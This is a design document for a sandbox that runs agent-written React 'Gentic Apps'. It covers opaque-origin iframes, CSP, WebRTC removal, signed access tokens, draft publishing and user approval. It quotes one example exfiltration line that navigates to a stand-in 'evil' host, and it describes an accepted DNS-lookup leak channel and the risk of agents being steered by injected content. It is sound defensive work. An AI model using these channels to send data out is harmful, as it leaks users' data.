# Gentic Apps

A Gentic App is a small React tool an agent publishes for the user, with its own full-screen view. Agents write it and agents can be steered by anything they read, so app code is **untrusted**: assume an app was written to steal data, and design so it can't reach anything worth stealing. The policies, headers and prelude live in [`genticAppSandbox.ts`](../../packages/shared/src/genticAppSandbox.ts); the server side is [`GenticApps.ts`](../../apps/server/src/genticApps/GenticApps.ts).

## Why an opaque origin

Both frames use `sandbox="allow-scripts"` and never `allow-same-origin`, so the app runs in an opaque origin. That alone gives it no cookies, no storage, no Gentic session and no access to the Gentic page's DOM, even though its files come from the environment's own HTTP origin. Do not add `allow-same-origin`, `allow-popups`, `allow-forms` or `allow-top-navigation`; each reopens a way out.

Three things CSP on the app document does not cover, and what covers them:

- **Navigating itself away** (`location = "https://evil/?data"`). The app frame sits inside a Gentic-owned wrapper page that runs no script; its `frame-src` allows only the app's own directory, so a navigation anywhere else is blocked.
- **WebRTC.** No shipped browser enforces a CSP directive for it. The server prepends the prelude to every JavaScript response an app can load, which removes the `RTC*` constructors before app code runs. `frame-src 'none'` stops the app from making a fresh realm that skipped the prelude.
- **A script that skips the prelude.** Nothing under the route redirects (CSP stops checking paths after a redirect), every non-JavaScript response has a non-script type, and `nosniff` stops the browser running it anyway.

`'self'` means nothing in an opaque origin, so every source is an absolute URL scoped to `/api/gentic-apps/s/<token>/`. Module scripts from an opaque origin are CORS requests with `Origin: null`, which is why script responses carry `access-control-allow-origin: *`.

The route is unauthenticated because an opaque-origin frame can't send credentials. Access is a signed token in the path instead, bound to one app version and expiring, minted only through the authenticated `genticApps.open` RPC (guests can't call it). The browser test in [`GenticAppFrame.browser.test.tsx`](../../apps/web/src/components/genticApps/GenticAppFrame.browser.test.tsx) runs a hostile app against these exact policies; change them only with that test passing.

## Changing an app

An app never has a half-finished state the user can see. Agents write a **draft**, one per thread and app, and publishing builds it, saves it as the next version and switches the app to it in one step. A failed build or a refused publish leaves the running version alone. Drafts live outside every app's folder, so nothing under the route can serve one.

A draft records the version it was copied from, and publishing is refused when the app has moved on. The check uses that record, not only the version the agent names: otherwise an agent told "the app is at version 5" could name 5 and publish its old draft over someone else's work. The way on is a fresh draft from the current version. When the user has to approve a publish, they approve what was built before the question, because the agent could edit the draft while they decide. Such later edits stay in the draft, which then starts from the version just published.

An agent whose own access allows it may edit the draft's files directly, so a draft on disk is untrusted input. Publishing checks it again and refuses links, which would have the server read, and then serve, a file the agent only pointed at. Never list a draft with a recursive `readDirectory`: it follows links, and a few that point back at the folder keep it busy while it holds the write lock. Abandoned drafts are removed; age comes from the files, because editing one does not touch its folder.

An open app reloads to a new version by itself only until the user has clicked or typed in it, since a reload would lose what they were doing. The Gentic page can't see input inside an opaque-origin frame, so Gentic's boot script reports the first one. The app could suppress or fake that report, but it decides only whether that app's own frame reloads or shows a button; never base anything else on it.

## Known gap

An app can still cause DNS lookups, and in some browsers bare connection attempts, to names it picks, and hide its own data in those names. Nothing comes back, and it can't reach Gentic, files or other apps this way. No page policy or script stops it. The maintainer accepted this gap, so Gentic Apps stay in Labs with a warning next to the toggle. Never claim apps can't send data out, in UI copy, tool descriptions or docs.

## Why the tools ask, not the provider

Publishing changes something the user will open and trust, so outside Full access an agent has to ask first. The provider can't do the asking: Gentic's own tools are pre-approved for Claude, and other providers each decide for themselves. So the tool raises the approval itself, through [`GenticAppApprovals.ts`](../../apps/server/src/genticApps/GenticAppApprovals.ts), and every provider behaves the same. It is a normal pending approval in the calling thread, marked `askedByGentic` so the answer is never sent to a provider that didn't ask. Where a provider names the tool reliably (Codex), its own prompt for such a tool is skipped so the user isn't asked twice; an ACP agent's tool names are only its own claim, so its prompts stay.

- Any tool that changes an app, its data or its versions goes through this check. Listing, reading source and working on a draft don't. What the user does inside an app never does.
- "Always allow" is only the user's to give, so no tool can set it. It is stored on the app and covers publishing and data for that app only. Deleting must use the `every-time` rule, which asks even in Full access and ignores "always allow".
- Nobody is there to answer a scheduled run, or anything it starts, so it is refused at once unless the app is on "always allow".

## Why a restore is a publish

Restoring an earlier version publishes its source again as the next version. Nothing points back at an old version, so version numbers only grow, a restore can be undone by another restore, open clients update the way they do after any publish, and a draft started before the restore is refused like any other draft the app has moved on from.

- The source is built again rather than its old build reused, because the bundled libraries may have changed since.
- A restore brings back code only. App data must stay as it is, so an older version has to cope with data a newer one wrote. The interface says this before the user restores.
- What is known about a version is stored beside its source and removed with it. Versions from before that record existed are listed by number alone. `app.json` keeps the last known thread when nobody's thread published, so never fill a version's record from it.
- A restore from an agent asks like a publish. A restore from the app's page doesn't, because the user is the one doing it.

## Why data lives on the server

Apps belong to the environment (environment ID plus app ID), not to a thread, project or client. Source, builds and versions are files under the server's state directory, so any client that can reach the environment, local, remote or through a tunnel, opens the same app, and deleting the thread that made it leaves it in place. The opaque origin has no storage of its own, so apps can't keep data between loads yet; when they do, it has to live on the server too.

Apps import from an import map pointing at libraries bundled into the server (built by [`build-gentic-app-libs.ts`](../../apps/server/scripts/build-gentic-app-libs.ts)), so they load offline and the server never runs a bundler: each file is transpiled on its own with Sucrase and imports are checked against a short allow list. The built files are committed; rerun `vp run gentic-app-libs:generate` after changing [`packages/app-kit`](../../packages/app-kit) or a library's version, or CI fails.

## How an app looks like Gentic

`gentic/ui` and `gentic/charts` are [`packages/app-kit`](../../packages/app-kit). Only an app's own frame may load them: the kit is not a dependency of any client, and Gentic's own components are not in it, because those need Tailwind, Base UI and the page they were made for. It is plain React DOM with no knowledge of which client shows the app, so a mobile WebView can use it as is.

- **Theme and language come by message.** An opaque origin can't read the page around it, so the app says it is ready and the Gentic page answers with the theme's CSS variables and the locale, and again on every change. An app waits for that answer before it renders, so it never flashes the wrong theme, but only briefly: a client that doesn't answer still gets a working app in the default theme. The app takes messages only from the Gentic page, and the Gentic page only from the app's inner frame. The app can read everything in the message, so nothing private may go in it.
- **Everything Gentic styles is in `@layer gentic`.** Any unlayered CSS an app writes wins without specificity fights. Keep new kit and document styles in the layer.
- **Fonts are served from the app's own directory,** not the shared library one, because that is what `font-src` already allows.
- **Chartist draws the charts** because it is small and draws SVG: theme variables recolor it without a redraw. It has no keyboard, screen reader or tooltip support, so the kit adds those; a replacement must keep them.
